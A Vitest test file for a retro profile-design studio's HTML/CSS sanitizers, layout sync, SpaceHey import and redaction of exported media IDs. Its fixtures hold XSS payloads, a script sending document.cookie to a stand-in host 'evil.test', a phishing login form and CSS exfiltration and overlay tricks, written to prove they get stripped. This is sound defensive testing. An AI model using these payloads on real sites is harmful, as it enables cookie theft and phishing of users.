import { describe, expect, it } from "vitest";
import { createDefaultProfileLayoutDocument } from "@retro-social/shared";
import {
  analyzeSpaceHeyImport,
  buildPortableExport,
  compileLayoutForSandbox,
  generateLayoutSource,
  redactLayoutForCommunitySubmission,
  sanitizeStudioCss,
  sanitizeStudioHtml,
  syncCodeToDocument,
} from "../index.js";

describe("Phase 4 AST HTML sanitizer (parse5)", () => {
  it("strips scripts, event handlers, iframes, svgs, forms, inline styles, and external images", () => {
    const hostile = `
      <div class="ps-box" onclick="alert(1)" style="position:fixed;inset:0">
        <script>fetch("https://evil.test/steal?c=" + document.cookie)</script>
        <iframe src="https://evil.test"></iframe>
        <svg onload="alert(2)"><script>alert(3)</script></svg>
        <form action="https://phish.test"><input type="password" name="pw"><button>Login</button></form>
        <img src="https://tracker.evil.test/pixel.png" onerror="alert(4)" alt="pixel">
        <img src="javascript:alert(5)" alt="js">
        <img src="data:text/html,<script>alert(6)</script>" alt="data">
        <a href="javascript:alert(7)">Click</a>
        <a href="https://example.com/safe">Safe Link</a>
        <p>Hello <strong>World</strong></p>
      </div>
    `;
    const res = sanitizeStudioHtml(hostile);
    expect(res.rejected).toBe(false);
    expect(res.html).not.toMatch(/<script|<iframe|<svg|<form|<input|<button/i);
    expect(res.html).not.toMatch(
      /onclick|onerror|onload|style=|javascript:|tracker\.evil|phish\.test/i,
    );
    expect(res.html).toContain('href="https://example.com/safe"');
    expect(res.html).toContain('rel="noopener noreferrer ugc"');
    expect(res.html).toContain("<p>Hello <strong>World</strong></p>");
    expect(res.diagnostics.length).toBeGreaterThanOrEqual(7);
  });

  it("allows resolved first-party media placeholders and rejects oversized payloads", () => {
    const mediaId = "11111111-1111-4111-8111-111111111111";
    const res = sanitizeStudioHtml(`<img src="ps-media://${mediaId}" alt="Retro Banner">`, {
      resolvedMediaUrls: {
        [`ps-media://${mediaId}`]: `/v1/media/${mediaId}?variant=display`,
      },
    });
    expect(res.imageCount).toBe(1);
    expect(res.referencedMediaIds).toEqual([mediaId]);
    expect(res.html).toContain(`src="/v1/media/${mediaId}?variant=display"`);
    expect(res.html).toContain('loading="lazy"');

    const tooBig = sanitizeStudioHtml("<p>" + "a".repeat(70_000) + "</p>");
    expect(tooBig.rejected).toBe(true);
    expect(tooBig.diagnostics[0]?.code).toBe("HTML_BUDGET_EXCEEDED");
  });
});

describe("Phase 4 AST CSS sanitizer (css-tree)", () => {
  it("blocks escapes, external url(), @import, @font-face, fixed/z-index, negative margins, vw/vh, attribute selectors, and host overrides", () => {
    const hostileCss = `
      @import url("https://evil.test/steal.css");
      @font-face { font-family: "EvilFont"; src: url("https://evil.test/f.woff2"); }
      nav, body, html, .site-header, .contact-panel { display: none !important; }
      a[href^="https://secret"] { background-image: url("https://exfil.evil.test/a"); }
      .ps-box {
        \\70 osition: \\66 ixed;
        position: sticky;
        z-index: 999999;
        margin-top: -200px;
        width: 100vw;
        height: 100vh;
        background-image: \\75 rl("https://evil.test/bg.png");
        color: #112233 !important;
        padding: 12px;
      }
      .ps-box::before { content: "FAKE LOGIN"; }
    `;

    const res = sanitizeStudioCss(hostileCss);
    expect(res.rejected).toBe(false);
    expect(res.css).not.toMatch(
      /@import|@font-face|evil\.test|position|sticky|fixed|z-index|-200px|100vw|100vh|display:\s*none|!important|::before|\[href/i,
    );
    expect(res.css).toContain(".ps-canvas .ps-box");
    expect(res.css).toContain("color: #112233;");
    expect(res.css).toContain("padding: 12px;");
  });

  it("permits safe gradients, curated fonts, and bounded media queries scoped under .ps-canvas", () => {
    const safeCss = `
      .ps-card {
        background-image: linear-gradient(180deg, #111111 0%, #222222 100%);
        font-family: "Courier New", monospace;
        border: 2px dashed #334455;
      }
      @media (max-width: 640px) {
        .ps-card { padding: 8px; }
      }
    `;
    const res = sanitizeStudioCss(safeCss);
    expect(res.rejected).toBe(false);
    expect(res.css).toContain(".ps-canvas .ps-card");
    expect(res.css).toMatch(/linear-gradient\(180deg,\s*#111111 0%,\s*#222222 100%\)/);
    expect(res.css).toMatch(/@media \(max-width:\s*640px\)/);
  });
});

describe("Phase 4 canonical layout engine, bidirectional sync, SpaceHey import & export redaction", () => {
  it("compiles default layout deterministically with Courier New and zero warnings", () => {
    const doc = createDefaultProfileLayoutDocument();
    const compiled = compileLayoutForSandbox(doc);
    expect(compiled.rejected).toBe(false);
    expect(compiled.diagnostics).toHaveLength(0);
    expect(compiled.sanitizedCss).toContain('"Courier New"');
    expect(compiled.sanitizedHtml).toContain('data-ps-section="sec_about"');
    expect(compiled.contentHash).toMatch(/^[0-9a-f]{64}$/);
  });

  it("preserves Tier 1 visual edits, Tier 2 custom CSS, and Tier 3 advanced HTML islands across Code -> Visual sync", () => {
    const doc = createDefaultProfileLayoutDocument();
    const generated = generateLayoutSource(doc);
    const editedHtml =
      generated.html.replace("Welcome to my corner of the web", "Updated Retro Headline") +
      `\n<div class="ps-code-island" data-ps-island="island_retro_marquee"><p>Handcrafted Retro Zine Box</p></div>`;
    const editedCss =
      generated.css.replace("#e8ecf2", "#101820") +
      `\n.ps-custom-ribbon { border: 2px double #ff66aa; padding: 6px; }`;

    const synced = syncCodeToDocument(editedHtml, editedCss, doc);
    expect(synced.rejected).toBe(false);
    expect(synced.syncTier).toBe(3);
    expect(synced.document.theme.pageBackgroundColor).toBe("#101820");
    expect(synced.document.sections[0]?.blocks[0]?.title).toBe("Updated Retro Headline");
    expect(synced.preservedIslandsCount).toBe(1);
    expect(synced.document.advancedCodeIslands[0]?.id).toBe("island_retro_marquee");
    expect(synced.document.customCss).toContain(".ps-canvas .ps-custom-ribbon");
  });

  it("analyzes SpaceHey CSS/HTML imports with full stripping diagnostics", () => {
    const spacehey = `
      <style>
        @import url("https://fonts.googleapis.com/css2?family=Press+Start+2P");
        body { background-color: #140f1a; color: #f3e8ff; font-family: "Courier New", monospace; }
        main { background-color: #1f1729; }
        nav .links { display: none !important; }
        .blurbs .heading { background-color: #9333ea; }
        a { color: #f472b6; }
        .profile-info { border: 2px dashed #c084fc; background-image: url("https://cdn.external.test/bg.gif"); }
      </style>
      <div class="my-zine"><script>alert(1)</script><p>SpaceHey Zine Bio</p></div>
    `;
    const result = analyzeSpaceHeyImport(spacehey);
    expect(result.report.detectedFormat).toBe("spacehey_css");
    expect(result.document.theme.pageBackgroundColor).toBe("#140f1a");
    expect(result.document.theme.surfaceColor).toBe("#1f1729");
    expect(result.document.theme.linkColor).toBe("#f472b6");
    expect(result.report.strippedExternalUrls.length).toBeGreaterThanOrEqual(2);
    expect(result.report.strippedHostOverrides).toContain("nav .links");
    expect(result.css).not.toMatch(/fonts\.googleapis|cdn\.external|nav/i);
    expect(result.html).not.toMatch(/<script/i);
  });

  it("redacts private media IDs and internal URLs in portable export", () => {
    const doc = createDefaultProfileLayoutDocument();
    const secretMediaId = "22222222-2222-4222-8222-222222222222";
    doc.theme.pageBackgroundMediaId = secretMediaId;
    doc.decorations[0] = {
      ...doc.decorations[0]!,
      enabled: true,
      mediaId: secretMediaId,
    };
    const compiled = compileLayoutForSandbox(doc);
    const exported = buildPortableExport(doc, compiled.sanitizedHtml, compiled.sanitizedCss);
    expect(exported.format).toBe("project-space-profile-layout-v1");
    expect(exported.document.theme.pageBackgroundMediaId).toBeNull();
    expect(exported.document.decorations[0]?.mediaId).toBeNull();
    expect(JSON.stringify(exported)).not.toContain(secretMediaId);
  });

  it("P4-REV-02: blocks CSS selector escape breakout, non-px unit bombs, box-shadow blackout, repeat() DoS, and preserves multi-layer background-image", () => {
    const hostileCss = `
      .ps-a\\2c \\20 body { color: #ff0000; }
      .ps-box {
        padding: 999em;
        margin-top: 500rem;
        width: 9999%;
        font-size: 99rem;
        line-height: 999;
        letter-spacing: 200px;
        border-width: 120px;
        outline: 500px solid #000000;
        box-shadow: 0 0 0 99999px #000000;
        grid-template-columns: repeat(100000, 1fr);
        color: #112233;
      }
      .ps-safe-multi {
        background-image: linear-gradient(90deg, #111111, #333333), url("ps-media://11111111-1111-4111-8111-111111111111");
      }
      .ps-unresolved {
        background-image: url("ps-media://99999999-9999-4999-8999-999999999999");
      }
    `;

    const res = sanitizeStudioCss(hostileCss, {
      allowPlaceholders: false,
      resolvedMediaUrls: {
        "11111111-1111-4111-8111-111111111111":
          "http://127.0.0.1:4000/v1/media/11111111-1111-4111-8111-111111111111/file?variant=display",
      },
    });

    expect(res.css).not.toMatch(/body\s*\{/i);
    expect(res.css).not.toMatch(/999em|500rem|9999%|99rem|999;|200px|120px|500px|99999px|100000/i);
    expect(res.css).toContain("color: #112233;");
    // Multi-layer background-image preserved gradient + rewritten resolved URL
    expect(res.css).toContain("linear-gradient(90deg");
    expect(res.css).toContain(
      "/v1/media/11111111-1111-4111-8111-111111111111/file?variant=display",
    );
    // Unresolved ps-media:// dropped when allowPlaceholders === false
    expect(res.css).not.toContain("99999999-9999-4999-8999-999999999999");
  });

  it("P5-CLS-01: strips personal /v1/media/<uuid> URLs, data-ps-media, emails, and ps-media:// from community submissions and portable exports", () => {
    const doc = createDefaultProfileLayoutDocument();
    const secretUuid = "33333333-3333-4333-8333-333333333333";
    doc.customCss = `.ps-box { background-image: url("/v1/media/${secretUuid}/file?variant=display"); /* contact@example.org */ }`;
    doc.advancedCodeIslands = [
      {
        id: "island-1",
        label: "Secret Island",
        kind: "html",
        source: `<div data-ps-media="${secretUuid}"><img src="http://127.0.0.1:4000/v1/media/${secretUuid}/file?variant=display" alt="me"></div>`,
      },
    ];
    doc.decorations[0] = {
      ...doc.decorations[0]!,
      enabled: true,
      caption: "Email private@example.com for details",
      mediaId: secretUuid,
    };

    const { redactedDocument } = redactLayoutForCommunitySubmission(doc, "Retro Synth Template");
    expect(redactedDocument.customCss).not.toContain(secretUuid);
    expect(redactedDocument.customCss).not.toContain("contact@example.org");
    expect(redactedDocument.advancedCodeIslands[0]?.source).not.toContain(secretUuid);
    expect(redactedDocument.advancedCodeIslands[0]?.source).not.toContain("data-ps-media");
    expect(redactedDocument.decorations[0]?.caption).not.toContain("private@example.com");

    // Even if a raw /v1/media/<uuid> URL is injected directly into sanitizer with allowPersonalMediaUrls: false, it is blocked
    const htmlRes = sanitizeStudioHtml(
      `<img src="http://127.0.0.1:4000/v1/media/${secretUuid}/file?variant=display" alt="x"><img src="http://127.0.0.1:4000/v1/studio/assets/retro-stars/file?variant=display" alt="ok">`,
      { allowPersonalMediaUrls: false },
    );
    expect(htmlRes.html).not.toContain(secretUuid);
    expect(htmlRes.html).toContain("/v1/studio/assets/retro-stars/file?variant=display");
    expect(htmlRes.referencedAssetSlugs).toContain("retro-stars");

    const cssRes = sanitizeStudioCss(
      `.ps-a { background-image: url("/v1/media/${secretUuid}/file?variant=display"); } .ps-b { background-image: url("/v1/studio/assets/retro-stars/file?variant=display"); }`,
      { allowPersonalMediaUrls: false },
    );
    expect(cssRes.css).not.toContain(secretUuid);
    expect(cssRes.css).toContain("/v1/studio/assets/retro-stars/file?variant=display");
    expect(cssRes.referencedAssetSlugs).toContain("retro-stars");

    // Portable export redacts customCss & advancedCodeIslands too
    const exported = buildPortableExport(doc, "<div/>", ".ps-a {}");
    expect(JSON.stringify(exported)).not.toContain(secretUuid);
  });

  it("P4-REC-03: syncCodeToDocument preserves hidden sections, CSS islands, and non-boilerplate @media blocks", () => {
    const doc = createDefaultProfileLayoutDocument();
    doc.sections[0]!.visible = false;
    doc.advancedCodeIslands = [
      { id: "css-1", label: "CSS Island", kind: "css", source: ".ps-custom { color: #ff00aa; }" },
    ];
    const generated = generateLayoutSource(doc);
    const customCss = `${generated.css}\n@media (max-width: 720px) { .ps-profile-section { padding: 4px; } }`;
    const synced = syncCodeToDocument(generated.html, customCss, doc);
    expect(synced.document.sections[0]?.visible).toBe(false);
    expect(synced.document.advancedCodeIslands.some((i) => i.kind === "css")).toBe(true);
    expect(synced.document.customCss).toContain("@media");
    expect(synced.document.customCss).toContain("padding");
  });
});
